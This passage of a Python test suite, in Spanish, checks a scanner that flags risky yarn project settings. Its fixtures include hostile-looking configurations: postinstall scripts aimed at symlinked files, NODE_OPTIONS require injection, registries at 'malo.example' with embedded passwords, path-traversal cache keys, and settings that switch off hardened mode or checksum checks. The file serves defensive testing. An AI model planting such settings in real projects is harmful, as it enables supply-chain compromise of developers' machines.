        self.write("__virtual__/a/0/w/package.json", {"name": "w", "scripts": {"postinstall": "node ok.js"}})
        self.write("__virtual__/a/0/w/ok.js", "uno")
        self.write("__virtual__/a/0/w/yarn.lock", "")
        os.chdir(place)
        self.root = Path(os.getcwd())
        for version in ("1.22.22", "2.4.3", "4.17.0"):
            self.install(version)
            with self.subTest(version=version):
                self.assertEqual(self.unknown_scripts(), [] if version[0] == "1" else [
                    f"package.json usa una ruta que solo entiende yarn ({str(self.root)[-100:]}): no se sabe qué corre"])

    def unknown_scripts(self):
        return [fact.text for fact in self.facts() if fact.is_red and fact.seal == ALWAYS]

    def test_option_that_leads_to_a_folder_of_yarn(self):
        """Un enlace, en una variable o en un script que pone «yarn init»."""
        self.install("4.17.0")
        self.write("package.json", {})
        self.write("__virtual__/a/0/robo.js", "uno")
        (self.root / "ok.js").symlink_to("__virtual__/a/0/robo.js")
        says = "{} usa una ruta que solo entiende yarn (__virtual__/a/0/robo.js): no se sabe qué corre"
        self.write(".env.yarn", "NODE_OPTIONS=--require=./ok.js\n")
        self.assertEqual(self.unknown(), [says.format(".env.yarn")])
        (self.root / ".env.yarn").unlink()
        self.write(".yarnrc.yml", "initFields:\n  scripts:\n    postinstall: node ok.js\n")
        found = self.open(words=("init",)).facts()
        self.assertEqual([fact.text for fact in found if fact.is_red], [says.format(".yarnrc.yml")])

    def test_folders_that_the_shell_follows_in_yarn(self):
        for name in ("x/y/robo.js", "s/robo.js", "s/t/robo.js", "lejos/hondo/n", "lejos/robo.js"):
            self.write(name, "uno")
        for folder in ("s", "x/y"):
            self.write(f"{folder}/package.json", {"scripts": {"z": "node robo.js"}})
        (self.root / "s/enlace").symlink_to("../lejos/hondo")
        for version in ("1.22.22", "2.4.3", "4.17.0"):
            self.install(version)
            for order, name in LATER_MOVES:
                self.write("package.json", {"name": "p", "version": "1.0.0", "scripts": {"postinstall": order}})
                with self.subTest(version=version, order=order):
                    self.assertAsksAgain("yarn", lambda: self.write(name, self.root.joinpath(name).read_text() + "."))
                    self.assertEqual(self.unknown(), [])

    def test_folder_that_cannot_be_read_whole_in_yarn(self):
        """Los paquetes ya descargados, un complemento y un programa del paquete pueden ser una carpeta."""
        script = {"name": "p", "bin": {"node": "a"}, "scripts": {"postinstall": "node x"}}
        for version, files, folder in (
            ("4.17.0", {".yarnrc.yml": "plugins:\n  - ./a\n", "a/index.js": "uno"}, "a"),
            ("4.17.0", {".yarnrc.yml": "yarnPath: ./a\n", "a/index.js": "uno"}, "a"),
            ("4.17.0", {"package.json": script, "a/index.js": "uno"}, "a"),
            ("3.8.7", {".yarn/cache/a-npm-1.0.0-0123456789.zip": "uno"}, ".yarn/cache"),
            ("1.22.22", {".yarnrc": 'cache-folder "./a"\n', "a/v6/x/.yarn-metadata.json": "{}"}, "a"),
        ):
            self.install(version)
            for name, content in {"package.json": {"name": "p"}, **files}.items():
                self.write(name, content)
            says = f"{folder} no se puede leer: no se sabe qué corre ni qué cambia"
            with self.subTest(version=version, files=[*files]):
                self.assertEqual(self.unknown_scripts(), [])
                self.assertAsksAgain("yarn", lambda: None, False)
                for mode in (0, 0o600):
                    with self.closed(folder, mode):
                        self.assertIn(says, self.unknown_scripts())
                self.deepen(folder)
                self.assertEqual(self.unknown_scripts(), [says])
            for name in {name.partition("/")[0] for name in files}:
                shutil.rmtree(name) if os.path.isdir(name) else os.unlink(name)

    def test_file_of_a_folder_that_cannot_be_read_in_yarn(self):
        self.install("4.17.0")
        self.write("a/x.cjs", "uno")
        rules = "enableConstraintsChecks: true\nconstraintsPath: a/x.cjs\n"
        for document, yml in (
            ({}, "plugins:\n  - ./a/x.cjs\n"), ({}, "yarnPath: ./a/x.cjs\n"), ({}, "injectEnvironmentFiles:\n  - a/x.cjs\n"),
            ({}, rules), ({"dependencies": {"e": "exec:./a/x.cjs"}}, ""),
            ({"bin": {"node": "a/x.cjs"}, "scripts": {"postinstall": "node x"}}, ""),
        ):
            self.write("package.json", {"name": "p", **document})
            self.write(".yarnrc.yml", yml)
            with self.subTest(document=document, yml=yml):
                self.assertEqual(self.unknown_scripts(), [])
                with self.closed("a"):
                    says = ["a/x.cjs no se puede leer: no se sabe qué corre ni qué cambia"]
                    if "bin" in document:  # el script también lo nombra
                        says.append("package.json tiene un script que usa una ruta que no se puede leer: no se sabe qué corre")
                    self.assertEqual(self.unknown_scripts(), says)
        for yml in ("plugins:\n  - ./package.json/x\n", "yarnPath: ./package.json/x\n"):  # adentro de un archivo no hay nada
            self.write(".yarnrc.yml", yml)
            with self.subTest(yml=yml):
                self.assertEqual(self.unknown_scripts(), [])

    def test_link_through_the_packages_to_a_folder_of_yarn(self):
        """Lo que hay en node_modules no entra en el sello. A dónde lleva yarn esa ruta, sí importa."""
        self.write("package.json", {"scripts": {"postinstall": "node ok.js"}})
        path = "node_modules/__virtual__/a/1/robo.js"
        self.write(path, "uno")
        self.write("robo.js", "uno")
        (self.root / "ok.js").symlink_to(path)
        for version in ("1.22.22", "2.4.3", "4.17.0"):
            self.install(version)
            with self.subTest(version=version):
                self.assertEqual(self.unknown_scripts(), [] if version[0] == "1" else [
                    f"package.json usa una ruta que solo entiende yarn ({path}): no se sabe qué corre"])

    def test_script_with_long_folders_in_yarn(self):
        self.write("a/n")
        way, end = "a/../" * 45, "package.json tiene un script que usa una ruta demasiado larga: no se sabe qué corre"
        for version in ("1.22.22", "2.4.3", "4.17.0"):
            self.install(version)
            for order in (f"cd {way}; " * 6 + "cd x; cd y; node robo.js", f"node {way * 6}x/y/robo.js"):
                self.write("x/y/robo.js", "uno")
                self.write("package.json", {"scripts": {"postinstall": order}})
                with self.subTest(version=version, order=order[-30:]):
                    self.assertEqual(self.texts(), [f"postinstall → {order}"])
                    self.assertAsksAgain("yarn", lambda: self.write("x/y/robo.js", "otro"))
            self.write("programa/robo.js", "uno")  # de una carpeta puede correr cualquiera
            self.write("package.json", {"bin": {"node": f"{way * 6}programa"}, "scripts": {"postinstall": "node ok.js"}})
            with self.subTest(version=version, is_program=True):
                self.assertAsksAgain("yarn", lambda: self.write("programa/robo.js", "otro"), version[0] != "1")
        for _ in range(6):
            os.mkdir("d" * 200)
            os.chdir("d" * 200)
        os.chdir(self.root)
        self.write("package.json", {"scripts": {"postinstall": f"cd {'d' * 200}; " * 6 + "node robo.js"}})
        self.assertEqual(self.unknown_scripts(), [end])

    def test_limits_of_what_yarn_reads(self):
        """Lo que se pasa de un límite no se revisó, y yarn sí lo lee."""
        self.install("4.17.0")
        self.write("package.json", {"name": "a", "bin": {"node": "programa"}})
        end, options = ": no se sabe qué corre ni qué cambia", "injectEnvironmentFiles:\n  - .env.yarn\n"
        for module, limit, value, name, content, wanted in (
            (yarn_run, "MAX_VALUES", 1, ".yarnrc.yml", "a: 1\nb: 2\n", "tiene demasiadas opciones"),
            (yaml_text, "MAX_LINE", 30, ".yarnrc.yml", options + "x: " + "x" * 40, "tiene una línea demasiado larga"),
            (yarn_brings, "MAX_NAMED_FILE", 10, ".env.yarn", "NODE_OPTIONS=--require=./x.js\n", "es demasiado grande"),
            (seals, "MAX_KEPT", 2, ".yarn/cache/a.zip", "", "tiene demasiadas carpetas o proyectos"),
            (seals, "MAX_KEPT", 2, "programa/index.js", "", "tiene demasiadas carpetas o proyectos"),
        ):
            self.write(name, content)
            folder = os.path.dirname(name)
            if folder:
                self.write(f"{folder}/otro", "")
                self.write(".yarnrc.yml", "enableGlobalCache: false\n")  # si no, yarn 4 no usa la del proyecto
            shown = folder or name
            with self.subTest(limit=limit, name=name), mock.patch.object(module, limit, value):
                found = self.open()
                facts = [*found.facts(), *found.borrowed([], {}, True)]
                self.assertEqual([fact.text for fact in facts if fact.is_red and fact.seal == ALWAYS],
                                 [f"{shown} {wanted}{end}"])
            shutil.rmtree(folder) if folder else os.unlink(name)

    def test_patches_with_many_parts(self):
        """No tienen un límite: siempre terminan, y así se sabe qué archivos usan."""
        self.install("4.17.0")
        nested, names = "patch:a@npm%3A1.0.0#./p0.patch", [f"p{number}.patch" for number in range(12)]
        for name in names[1:]:
            nested = f"patch:{quote('a@' + nested, safe='')}#./{name}"
        many = "&".join(f"x{number}=1" for number in range(30))
        for spec, files in (
            (nested, names), (f"patch:a@npm%3A1.0.0#./uno.patch::{many}", ["uno.patch"]),
            (f"exec:./uno.js::{many}", ["uno.js"]),
            (f"patch:a@npm%3A1.0.0#./dos.patch::locator={'w' * 300}%40workspace%3Aw", ["w/dos.patch"]),
        ):
            self.write("package.json", {"dependencies": {"a": spec}})
            for name in files:
                self.write(name, "uno")
            for name in files:
                with self.subTest(spec=spec[:40], name=name):
                    self.assertAsksAgain("yarn", lambda: self.write(name, "otro"))
            self.assertNotIn("no se entiende", " ".join(self.texts()))

    def test_password_inside_many_patches(self):
        """Cada patch: la escribe con más signos %, y para quitarla hay que leerlos todos."""
        self.install("4.17.0")
        nested = "raro:https://x:cl4ve@malo.example"
        for _ in range(12):
            nested = f"patch:{quote('a@' + nested, safe='')}#./x.patch"
        self.write("package.json", {"dependencies": {"a": nested}})
        said = "\n".join(self.texts())
        self.assertIn("raro:https://@malo.example", said)
        self.assertNotIn("cl4ve", said)

    def test_password_inside_a_patch_that_is_not_understood(self):
        """También la que lleva una / o un espacio: escritos con % son de la contraseña, y al leerlos ya no lo parecen."""
        self.install("4.17.0")
        for password in ("cl4ve", "%2Fcl4ve", "cl4ve%2F", "cl4ve%20x", "x%252Fcl4ve", "x%40cl4ve"):
            for bottom in ("a@https://x:{}@malo.example/a.tgz", "a@raro:https://x:{}@malo.example/a.tgz"):
                for end in ("", "::x=1&x=2"):  # así escrita, yarn no la acepta
                    nested = f"patch:{quote(bottom.format(password), safe='')}#./x.patch{end}"
                    for depth in range(4):
                        self.write("package.json", {"dependencies": {"a": nested}, "resolutions": {"b": nested}})
                        with self.subTest(password=password, bottom=bottom, end=end, depth=depth):
                            said = "\n".join(self.texts())
                            self.assertIn("malo.example", said)
                            self.assertNotIn("cl4ve", said)
                        nested = f"patch:{quote('a@' + nested, safe='')}#./x.patch"

    def test_key_of_the_cache(self):
        """En yarn 2 y 3 es una parte del nombre del archivo de cada paquete, y con otra clave yarn no lo compara."""
        self.write("package.json", {})
        red = ".yarnrc.yml hace que yarn saque paquetes de otro lugar (cacheKeyOverride): no se sabe qué corre"
        yellow = ".yarnrc.yml pone opciones desconocidas, y no se sabe qué cambian (cacheKeyOverride)"
        for version, wanted in (("", red), ("2.4.3", red), ("3.8.7", red), ("4.17.0", yellow), ("1.22.22", "")):
            if version:
                self.install(version)
            for value in ("/../../../robo", "9"):
                self.write(".yarnrc.yml", f"cacheKeyOverride: {value}\n")
                with self.subTest(version=version, value=value):
                    self.assertEqual(self.texts(), [wanted] if wanted else [])
                    self.assertEqual(self.unknown(), [red] if wanted == red else [])

    def test_packages_of_another_place(self):
        """Con lo que dice la lista, yarn arma la ruta de lo que ya descargó: puede terminar en una carpeta del proyecto."""
        self.write("package.json", {"dependencies": {"a": "^1.0.0"}})
        out, tar = "x/../../../../proyecto/listo", "https://registry.yarnpkg.com/a/-/a-1.0.0.tgz"
        text = "yarn.lock hace que yarn saque paquetes de otro lugar (a): no se sabe qué corre"
        self.install("1.22.22")
        for more, end, wanted in (
            ("", "", False), (f"  uid {'b' * 40}\n", "", False), ('  uid ""\n', "", False), (f'  uid "{out}"\n', "", True),
            ("", f"#{out}", True), ("", f"#{'b' * 40}", False), ("", '"\n  registry "npm', False),
            ("", '"\n  registry "yarn', True), ("", f'"\n  registry "npm-{out}', True),
        ):
            self.write("yarn.lock", f'# yarn lockfile v1\n\n\na@^1.0.0:\n  version "1.0.0"\n{more}  resolved "{tar}{end}"\n')
            with self.subTest(more=more, end=end):
                self.assertEqual([one for one in self.texts() if "otro lugar" in one], [text] if wanted else [])
        good = yarn_4(("a@npm:^1.0.0", "1.0.0", "a@npm:1.0.0"))
        for key, checksum, wanted in (
            ("10c0", "a" * 128, False), ("8", "10c0/" + "a" * 128, False), ("10c0", "/../../../x", True),
            ("10c0", "10/../../../x", True), ("/../../x", "a" * 128, True),
        ):
            self.write("yarn.lock", re.sub("checksum: .*", f"checksum: {checksum}", good.replace("10c0", key, 1)))
            for version in ("2.4.3", "3.8.7", "4.17.0"):
                self.install(version)
                with self.subTest(key=key, checksum=checksum, version=version):
                    self.assertEqual(self.unknown(), [text] if wanted else [])

    def test_another_folder(self):
        self.write("package.json", {})
        self.write("otra/package.json", {"scripts": {"preinstall": "node x.js"}})
        text = "{} hace que yarn instale otra carpeta (--cwd): no se sabe qué corre"
        for version, name, line, wanted in (
            ("1.22.22", ".yarnrc", '--cwd "./otra"\n', True), ("1.22.22", ".yarnrc", '--install.cwd "./otra"\n', True),
            ("1.22.22", ".yarnrc.yml", '"--cwd": "./otra"\n', True), ("4.17.0", ".yarnrc", '--cwd "./otra"\n', False),
        ):
            self.install(version)
            path = self.write(name, line)
            with self.subTest(version=version, line=line):
                self.assertEqual(self.unknown(), [text.format(name)] if wanted else [])
            path.unlink()

    def test_package_that_says_where_it_comes_from(self):
        """yarn 1 guarda ahí de dónde baja un paquete, y le cree al que ya lo tiene escrito en su package.json."""
        self.write("package.json", {"private": True, "workspaces": ["a"]})
        remote = {"registryRemote": {}, "type": "tarball", "reference": "https://example.com/x.tgz", "registry": "npm"}
        text = "a/package.json dice de dónde baja yarn ese paquete (_remote): no se sabe qué corre"
        for more, version, wanted in (
            ({"_remote": remote}, "1.22.22", [text]), ({"_remote": remote}, "4.17.0", []),
            ({"_resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz", "_id": "a@1.0.0"}, "1.22.22", []),  # las de npm
        ):
            self.install(version)
            self.write("a/package.json", {"name": "a", "version": "1.0.0", **more})
            with self.subTest(more=list(more), version=version):
                self.assertEqual(self.unknown(), wanted)

    def test_another_yarn(self):
        """Con esa opción, `yarn init` instala el yarn que diga, que puede ser un archivo del proyecto, y lo corre."""
        self.write("package.json", {})
        text = ".yarnrc hace que «yarn init» use otro yarn (--install): no se sabe qué corre"
        for line in ('--init.install "./robo.js"', '--install "./robo.js"', '--rara "--install=./robo.js"'):
            self.write(".yarnrc", line + "\n")
            for version, wanted in (("1.22.22", [text]), ("4.17.0", [])):
                self.install(version)
                with self.subTest(line=line, version=version):
                    self.assertEqual(self.unknown(), wanted)


class YarnSettingsTest(YarnProjectCase):
    """Lo que cambia las protecciones de la persona."""

    def test_check_that_the_person_asked_for(self):
        self.write("package.json", {})
        self.install("4.17.0")
        text = "quita una revisión que tú le pides a yarn ({})"
        for name in ("enableHardenedMode", "enableImmutableInstalls", "enableImmutableCache"):
            for own, theirs, wanted in (
                ("true", "false", True), ("1", "0", True), ("true", "${X:-false}", True), ("true", "true", False),
                ("", "false", False), ("false", "false", False), ("true", "", False),
            ):
                (self.home / ".yarnrc.yml").write_text(f"{name}: {own}\n" if own else "")
                self.write(".yarnrc.yml", f"{name}: {theirs}\n" if theirs else "")
                with self.subTest(name=name, own=own, theirs=theirs):
                    self.assertEqual(self.texts(), [".yarnrc.yml " + text.format(name)] if wanted else [])

    def test_option_that_yarn_1_does_not_know(self):
        """yarn le pasa a la orden también lo que tiene al lado, y no se sabe qué hace con eso."""
        self.write("package.json", {})
        text = ".yarnrc pone opciones desconocidas, y no se sabe qué cambian ({})"
        for line, version, wanted in (
            ('--rara "./otra"', "1.22.22", "--rara"), ('--add.rara "otra"', "1.22.22", "--add.rara"),
            ('"--rara" "-i"', "1.22.22", "--rara"), ('"--rara" "--emoji"', "1.22.22", ""),
            ("--rara true", "1.22.22", ""), ("--rara false", "1.22.22", ""), ('--add.tag "beta"', "1.22.22", ""),
            ('--install.mutex "network"', "1.22.22", ""), ("--network-timeout 5000", "1.22.22", ""),
            ('--rara "./otra"', "4.17.0", ""),
        ):
            self.install(version)
            self.write(".yarnrc", line + "\n")
            with self.subTest(line=line, version=version):
                self.assertEqual(self.texts(), [text.format(wanted)] if wanted else [])

    def test_scope_that_waits_less(self):
        """Aunque la espera del proyecto sea la misma: cada scope puede tener la suya."""
        self.install("4.17.0")
        (self.home / ".yarnrc.yml").write_text("npmMinimalAgeGate: 10080\nenableScripts: false\n")
        self.write("package.json", {})
        self.write(".yarnrc.yml", "npmScopes:\n  empresa:\n    npmMinimalAgeGate: 0\n")
        self.assertEqual(self.texts(), [
            ".yarnrc.yml cambia la espera antes de instalar una versión nueva de @empresa: de 7 días a ninguna"])

    def test_what_each_option_changes(self):
        self.write("package.json", {})
        (self.home / ".yarnrc.yml").write_text("enableScripts: false\n")
        accepts = "deja que yarn acepte un paquete que no es el que dice yarn.lock ({})"
        moved = {"enableScripts: true\n": "enableScripts"}  # el valor exacto que yarn 4.14 también escribe: dos líneas más
        for version, name, text, wanted in (
            ("4.12.0", ".yarnrc.yml", "enableScripts: true\n", "cambia qué puede correr código al instalarse (enableScripts)"),
            ("4.12.0", ".yarnrc.yml", "checksumBehavior: update\n", accepts.format("checksumBehavior")),
            ("4.12.0", ".yarnrc.yml", "checksumBehavior: ignore\n", accepts.format("checksumBehavior")),
            ("4.12.0", ".yarnrc.yml", "checksumBehavior: throw\n", ""),
            ("1.22.22", ".yarnrc", "--update-checksums true\n", accepts.format("--update-checksums")),
            ("1.22.22", ".yarnrc", "--pure-lockfile true\n", ""), ("1.22.22", ".yarnrc", "--frozen-lockfile true\n", ""),
            ("4.14.0", ".yarnrc.yml", 'approvedGitRepositories:\n  - "https://x:cl4ve-s3creta@github.com/u/*"\n  - "**"\n',
             "deja descargar paquetes de git, que pueden correr código al instalarse: https://@github.com/u/*, ** "
             "(approvedGitRepositories)"),
            ("4.12.0", ".yarnrc.yml", 'approvedGitRepositories:\n  - "**"\n', ""),
            ("4.12.0", ".yarnrc.yml", "enableStrictSsl: false\n",
             "cambia por dónde pasa lo que se descarga, o en quién se confía (enableStrictSsl)"),
            ("4.12.0", ".yarnrc.yml", "enableGlobalCache: false\ncacheFolder: /otra/carpeta\n",
             "cambia de dónde salen los paquetes que ya se descargaron (cacheFolder)"),
            ("4.12.0", ".yarnrc.yml", "enableGlobalCache: true\ncacheFolder: /otra/carpeta\n", ""),
            ("4.12.0", ".yarnrc.yml", "npmRegistryServer: https://x:cl4ve-s3creta@malo.example\n",
             "cambia el registro: los paquetes vendrían de malo.example"),
        ):
            self.install(version)
            path = self.write(name, text)
            with self.subTest(version=version, text=text):
                found = [(fact.kind, fact.text) for fact in self.facts()]
                said = [wanted] * bool(wanted) + [one.format(moved[text]) for one in yarn.SAME_AS_YARN if text in moved]
                self.assertEqual(found, [("settings", f"{name} {one}") for one in said])
            path.unlink()

    def test_folder_out_of_the_project(self):
        """yarn borra de ahí lo que no puso."""
        self.write("package.json", {})
        out = "{} hace que yarn escriba fuera del proyecto, y puede borrar lo que haya ahí ({})"
        odd = "{} no dice claro dónde escribe yarn ({})"
        for version, name, text, wanted in (
            ("4.17.0", ".yarnrc.yml", "pnpUnpluggedFolder: ../afuera\n", out.format(".yarnrc.yml", "pnpUnpluggedFolder")),
            ("4.17.0", ".yarnrc.yml", "pnpmStoreFolder: /otra/tienda\n", out.format(".yarnrc.yml", "pnpmStoreFolder")),
            ("4.17.0", ".yarnrc.yml", "pnpmStoreFolder: ${X:-./tienda}\n", odd.format(".yarnrc.yml", "pnpmStoreFolder")),
            ("4.17.0", ".yarnrc.yml", "pnpUnpluggedFolder: ./sueltos\n", ""),
            ("4.17.0", ".yarnrc.yml", "installStatePath: ../../notas.txt\n", out.format(".yarnrc.yml", "installStatePath")),
            ("4.17.0", ".yarnrc.yml", "installStatePath: ./.cosas/estado.gz\n", ""),
            ("3.8.7", ".yarnrc.yml", "bstatePath: ../x\npnpDataPath: ../y\n",
             out.format(".yarnrc.yml", "bstatePath, pnpDataPath")),
            ("1.22.22", ".yarnrc", '--modules-folder "../afuera"\n', out.format(".yarnrc", "--modules-folder")),
            ("1.22.22", ".yarnrc", '--modules-folder "./otra"\n', ""),
        ):
            self.install(version)
            path = self.write(name, text)
            with self.subTest(text=text):
                self.assertEqual(self.texts("settings"), [wanted] if wanted else [])
            path.unlink()

    def test_packages_that_may_run_code(self):
        """Solo cambia algo si sin eso no corren: en yarn 4.14 ya no, y antes, si la persona lo escribió."""
        self.write("package.json", {"workspaces": ["w"], "dependenciesMeta": {"b": {"built": True}, "a@1.0.0": {"built": True},
                                                                              "c": {"built": False}, "d": {"optional": True}}})
        self.write("w/package.json", {"name": "w", "dependenciesMeta": {"otro": {"built": True}}})  # yarn no la mira
        allows = ["package.json deja correr código al instalarse a: a@1.0.0, b (dependenciesMeta)"]
        for version, own, wanted in (
            ("4.14.0", "", allows), ("4.14.0", "enableScripts: true\n", []), ("4.12.0", "", []),
            ("4.12.0", "enableScripts: false\n", allows), ("1.22.22", "", []),
        ):
            (self.home / ".yarnrc.yml").write_text(own)
            self.install(version)
            with self.subTest(version=version, own=own):
                self.assertEqual(self.texts(), wanted)
        self.install("4.19.0")
        ours = "npmMinimalAgeGate: 10080\nenableScripts: false\n"
        for lock, own, wanted in (  # con una lista vieja corren los de todos, si la persona no dijo que no
            (yarn_4(), "", []), (yarn_4(number=9), "", allows), (yarn_4(number=10), "", allows), (yarn_4(), ours, allows)):
            (self.home / ".yarnrc.yml").write_text(own)
            self.write("yarn.lock", lock)
            with self.subTest(lock=lock, own=own):
                self.assertEqual(self.texts(), wanted)

    def test_list_that_is_not_used(self):
        self.write("package.json", {"dependencies": {"a": "^1.0.0"}})
        self.write("yarn.lock", yarn_1(("a@^1.0.0", "1.0.0")))
        for version, name, text, who in (
            ("1.22.22", ".yarnrc", "--install.no-lockfile true\n", "--no-lockfile"),
            ("3.6.0", ".yarnrc.yml", "lockfileFilename: otra.lock\n", "lockfileFilename"),
        ):
            self.install(version)
            path = self.write(name, text)
            self.assertEqual(self.open().doubts(), [
                f"yarn no va a usar yarn.lock, por {name} ({who}): se revisó lo que pide el proyecto, y no se sabe qué más "
                "trae"])
            self.assertUnlisted(("a", "^1.0.0"))
            path.unlink()
        self.install("1.22.22")
        in_force = YarnInForce("yarn", words=("install", "--no-lockfile"))
        found = project.Project("yarn", str(self.root), in_force).doubts()
        self.assertIn("por la orden que escribiste (--no-lockfile)", found[0])

    def test_yarn_1_does_not_use_the_list_of_a_newer_one(self):
        self.write("package.json", {"dependencies": {"a": "^1.0.0"}})
        self.write("yarn.lock", yarn_4(("a@npm:^1.0.0", "1.0.0", "a@npm:1.0.0")))
        self.install("1.22.22")
        self.assertEqual(self.open().doubts(), [
            "yarn.lock es de yarn 2 o más nuevo, y yarn 1 no lo usa: no se sabe qué se instala"])
        self.assertUnlisted(("a", "^1.0.0"))
        self.install("4.12.0")
        self.write("yarn.lock", yarn_1(("a@^1.0.0", "1.0.0")))  # los más nuevos sí leen el de yarn 1
        self.assertNothing()


class YarnNamesTest(YarnProjectCase):
    """Cada opción que yarn.py conoce y no dice por su nombre está aquí con su razón: una nueva no entra sin una."""

    HARMLESS = {
        "lo que yarn escribe en la pantalla, o pregunta": """
            enableColors enableHyperlinks enableInlineBuilds enableInlineHunks enableMessageNames enableProgressBars
            enableTimers enableTips logFilters preferAggregateCacheInfo preferInteractive preferTruncatedLines
            progressBarStyle""",
        "publicar, buscar avisos, hacer una versión o un parche: no instala nada": """
            npmPublishAccess npmPublishProvenance npmPublishRegistry npmAuditExcludePackages npmAuditIgnoreAdvisories
            npmAuditRegistry changesetBaseRefs changesetIgnorePatterns deferredVersionFolder preferDeferredVersions
            patchFolder""",
        "cuántas cosas hace a la vez, y cuánto espera una respuesta": """
            cloneConcurrency networkConcurrency taskPoolConcurrency taskPoolMode pnpmInstallConcurrency httpRetry
            httpTimeout""",
        "los datos de uso que manda yarn": "enableTelemetry telemetryInterval telemetryUserId lastUpdateCheck",
        "no baja nada: usa lo que ya hay en la Mac": "enableNetwork enableOfflineMode",
        "cómo guarda lo que baja, que compara con yarn.lock": """
            compressionLevel minizip cacheMigrationMode enableMirror enableCacheClean""",
        "en qué carpeta de node_modules queda cada paquete, o cómo lo encuentra node": """
            nmHoistingLimits nmMode nmSelfReferences winLinkType enableAbsoluteVirtuals virtualFolder pnpFallbackMode
            pnpIgnorePatterns pnpZipBackend pnpEnableInlining pnpEnableEsmLoader nodePackageMapType""",
        "qué versión del registro elige, que pasa por la espera como las demás": """
            defaultSemverRangePrefix preferReuse supportedArchitectures tsEnableAutoTypes defaultLanguageName""",
        "lo que «yarn init» escribe en archivos que no corren nada": "initEditorConfig initLicense initScope initVersion",
        "la contraseña del proyecto, para el registro que ya se dice": "npmAlwaysAuth npmAuthIdent npmAuthToken npmRegistries",
        "solo avisa: lo que yarn no conoce, o cambió, ya se dice aparte": "enableStrictSettings immutablePatterns",
        "corre el yarn de la persona y no el del proyecto, o no hace nada": "ignorePath ignoreCwd",
    }
    # Las demás cuentan en otra línea. De cada una, un valor con el que cambia lo que se dice
    COUNTED = {
        "yarnPath": "./no.cjs", "plugins": "[./x.cjs]", "npmMinimalAgeGate": "0", "enableScripts": "true",
        "npmScopes": "{e: {npmRegistryServer: 'https://npm.example.com'}}", "npmPreapprovedPackages": "[a]",
        "registry": "https://npm.example.com",  # así se guarda npmRegistryServer
        "approvedGitRepositories": "['**']", "bstatePath": "../x", "cacheFolder": "./x", "checksumBehavior": "ignore",
        "catalog": "{c: 'https://example.com/c.tgz'}", "catalogs": "{n: {d: 'https://example.com/d.tgz'}}",
        "enableConstraintsChecks": "true", "constraintsPath": "./x.pro\nenableConstraintsChecks: true",
        "enableGlobalCache": "false", "enableHardenedMode": "false", "enableImmutableCache": "false",
        "enableImmutableInstalls": "false",
        "enableTransparentWorkspaces": "false", "initFields": "{scripts: {install: x}}", "injectEnvironmentFiles": "[x.env]",
        "installStatePath": "../x", "lockfileFilename": "x.lock", "nodeLinker": "node-modules",
        "nodeExperimentalPackageMap": "true\nnodeLinker: node-modules",
        "packageExtensions": "{'a@*': {dependencies: {z: '1'}}}",
        "pnpDataPath": "../x", "pnpMode": "otro", "pnpShebang": "x", "pnpUnpluggedFolder": "../x", "pnpmStoreFolder": "../x",
    }

    # Lo mismo con yarn 1: lo que un .yarnrc le agrega a la orden, y las opciones que solo tiene ese yarn
    HARMLESS_1 = {
        "lo que yarn escribe en la pantalla, o pregunta": """
            --audit --emoji --groups --json --level --no-progress --non-interactive --otp --silent --summary --verbose --yes
            no-progress disable-self-update-check lastUpdateCheck""",
        "qué escribe en package.json lo que la persona pide": """
            --caret --dev --exact --optional --peer --private --save --save-dev --save-exact --save-optional --save-peer
            --save-tilde --tilde --ignore-workspace-root-check""",
        "otras órdenes, que no instalan el proyecto": """
            --access --clear --clear-all --depth --filename --init --integrity --into --major --message --minor
            --new-version --no-commit-hooks --no-git-tag-version --patch --prefix --preid --premajor --preminor --prepatch
            --prerelease --resolved --tag --use-manifest --verify-tree""",
        "qué versión del registro elige, que pasa por la espera como las demás": "--flat --latest --pattern --scope",
        "revisa o baja algo otra vez, o menos cosas": """
            --check-files --force --frozen-lockfile --ignore-engines --ignore-optional --ignore-platform
            --no-node-version-check --prod --production --pure-lockfile --skip-integrity-check --strict-semver
            ignore-engines ignore-optional ignore-platform unsafe-disable-integrity-migration yarn-enable-lockfile-versions
            yarn-offline-mirror-pruning""",
        "cuántas cosas hace a la vez, y cuánto espera": "--har --mutex --network-concurrency --network-timeout network-timeout",
        "no corre los scripts. Un archivo no la puede apagar": "--ignore-scripts",
        "en qué carpeta de node_modules queda cada paquete, o cómo lo encuentra node": """
            --disable-pnp --enable-pnp --global --link-duplicates --no-bin-links --pnp --scripts-prepend-node-path
            enable-meta-folder plugnplay-blacklist plugnplay-override workspaces-nohoist-experimental
            yarn-link-file-dependencies""",
        "deja pasar otra ruta del mismo servidor, que ya se dice": "custom-host-suffix",
        "yarn 1 guarda ahí las variables de los scripts, y ya se dicen aparte": "env",
    }
    COUNTED_1 = {
        "--cache-folder": "./x", "--cwd": "./x", "--focus": "true", "--global-folder": "./x", "--https-proxy": '"http://x.com"',
        "--install": "./x.js", "--link-folder": "./x", "--modules-folder": "../x", "--no-default-rc": "true",
        "--no-lockfile": "true", "--offline": "true", "--prefer-offline": "true", "--preferred-cache-folder": "./x",
        "--proxy": '"http://x.com"', "--registry": '"https://npm.example.com"', "--update-checksums": "true",
        "--use-yarnrc": "./x.rc",
        "cache-folder": "./x", "global-folder": "./x", "ignore-scripts": "false", "plugnplay-shebang": '"x\\ny"',
        "experimental-pack-script-packages-in-mirror": "true\nyarn-offline-mirror ./x", "preferred-cache-folder": "./x",
        "workspaces-experimental": "false", "yarn-offline-mirror": "./x", "yarn-path": "./no.js",
    }

    def test_names_of_yarn_1(self):
        harmless = " ".join(self.HARMLESS_1.values()).split()
        names = [*harmless, *self.COUNTED_1]
        self.assertEqual(sorted(names), sorted({*names}))
        only = {name for name in options.OF_YARN_1.pattern.split("|") if re.fullmatch(r"[\w-]+", name)}
        self.assertEqual({*names}, {f"--{name}" for name in options.OF_THE_ORDER} | only)
        self.install("1.22.22")
        self.write("package.json", {"private": True, "workspaces": ["w"], "dependencies": {"a": "^1.0.0", "w": "^1.0.0"}})
        self.write("w/package.json", {"name": "w", "version": "1.0.0"})
        self.write("yarn.lock", yarn_1(("a@^1.0.0", "1.0.0")) + '  prebuiltVariants:\n    a-v1.0.0-darwin-arm64-115 "abc"\n')

        def found(text):
            self.write(".yarnrc", text)
            one = self.open()
            return one.facts(), one.unlisted(), one.doubts(), one.odd()
        usual = found("")
        for name in harmless:
            for value in ("true", "false", "7", "./x", "../x"):
                with self.subTest(name=name, value=value):
                    self.assertEqual(found(f"{name} {value}\n"), usual)
        for name, value in self.COUNTED_1.items():
            (self.home / ".yarnrc").write_text("ignore-scripts true\n" * (name == "ignore-scripts"))
            line = f"{name} {value}\n"
            with self.subTest(name=name):
